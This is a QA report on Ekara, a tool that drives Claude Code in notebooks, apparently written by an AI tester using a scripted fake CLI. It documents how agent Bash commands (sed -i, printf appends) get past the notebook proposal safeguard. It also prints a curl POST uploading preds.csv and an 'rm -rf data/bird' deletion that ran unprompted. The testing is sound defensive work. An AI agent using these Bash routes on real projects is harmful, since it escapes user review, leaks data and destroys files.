# QA round 6: computer vision engineer (Claude Code driver, Connect a model)

## Verdict: DON'T SHIP

A Claude Code turn can rewrite or extend a notebook through Bash, with no proposal and no prompt.

Counts: 1 blocker, 1 major, 4 minor.

**Setup.** `claude-code-driver` at aca25b7, real core on port 8767, mock provider and fake Ollama on 8769, the repo's fake CLI as Claude Code (scripted turns), Chromium 1440 and 1280. No real API keys or provider calls. Project, scripts and screenshots are under `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer`. All my processes are stopped. No code changed, nothing committed.

**Real CLI: not tested.** The auto-mode permission check blocked my planned real turn, which asked the model to edit a notebook "however you can". I did not try another way. So whether a real model would take the Bash route is unknown. The finding below shows that Ekara allows it.

## Blocker

### B1. Bash writes to a notebook bypass proposals
- **Steps.** With `cv.py` open and accepted cells in it, a turn runs `sed -i 's/value_counts()/value_counts().head(1)/' cv.py`, then `printf '...# %% id=cbbbbbb...' >> cv.py`.
- **Expected.** Denied and turned into a proposal, as for Write and Edit.
- **Actual.** Both run with no prompt. The accepted cell is changed and a new cell appears. The new cell has no agent badge or marker, and the edited one still reads only "agent-written". The only signs are "stale" and "1 file changed by this turn" (with no reviewer configured). **Run all** would execute the new cell. `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer/shots/smuggled.png`, `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer/shots/sheet.png`
- **What holds.** `Write` and `Edit` on `cv.py`, and `Write` of a new `# %%` notebook, were denied. `ekara_run_cells` refused the smuggled cell.
- **Cause.** `claude_code/policy.py`: any Bash command not on the deny or approval lists is allowed.
- **Fix direction (not tested).** Command matching will not catch this. Compare notebooks before and after each Bash call, then restore them and offer the change as a proposal.

## Major

### M1. Bash sends data out and deletes data without asking
- **Steps.** The same turn runs `curl -X POST --data-binary @preds.csv http://127.0.0.1:8769/...` and `rm -rf data/bird`.
- **Actual.** Both run with no prompt. My local server received the upload, and the ten images were gone. `WebFetch` of a URL does ask, as "reaches the network", so the privacy rule is easy to get round.
- **Note.** Design 08 allows Bash inside the project by default, so this is a design choice to revisit. The Files panel did list the ten deletions.
- **Fix direction.** Ask for network and delete commands, or ask for Bash by default.

## Minor
1. **The reviewer step recommends a key that was just refused.** After OpenAI rejected a key, its card reads "key saved" and the reviewer list marks OpenAI "recommended". Choosing it does fail cleanly on the test.
2. **"Not installed" gives no install link.** The Claude Code card says "install it", while the Ollama card has an Install link. `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer/shots/cc-missing.png`
3. **Usage records cut off "API-eq."** The cost column shows "$0.012 API…" in the flyout. `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer/shots/sheet.png`
4. **Class ids count as uncited numbers.** "class 0" and "class 2" are underlined and counted in "5 uncited", which buries the real one (93.5%). `/tmp/claude-0/-home-user/be36612a-3131-515d-8bdd-de83e8baaf7e/scratchpad/qa/r6-cv-engineer/shots/answer.png`

## What worked
- **Connect a model.** A newcomer can get set up unaided. Wrong key, unreachable, out of credit, rate limit, server error and unknown model each get a plain title, a next step and the provider's message. Claude Code states (signed out, too old, not installed) are clear and disable the button. Ollama absent and present, the model radios, the reviewer test and the demo all worked.
- **Claude Code flow.** Connect, then a proposal rejected (file unchanged), then a plan accepted and run section by section.
- **Citations.** 305 verified; a made-up 0.99 marked invalid; 93.5% marked uncited.
- **Prompts.** The outside-project write shows the full path, focus starts on Deny, Enter denies, and "Allow for this session" says what it covers. WebFetch shows the URL.
- **Cost and limits.** "API-equivalent ... (not billed by Ekara)" is kept out of spend. Five turns at $0.012 total $0.061, as expected. The plan limit reads "5-hour 87%" with its reset time, though not whether that is used or left.
- No page errors.

## Not covered
The real CLI, allow once and allow for session, interrupt, plan mode, reload of a permission record, and the other providers' success paths.
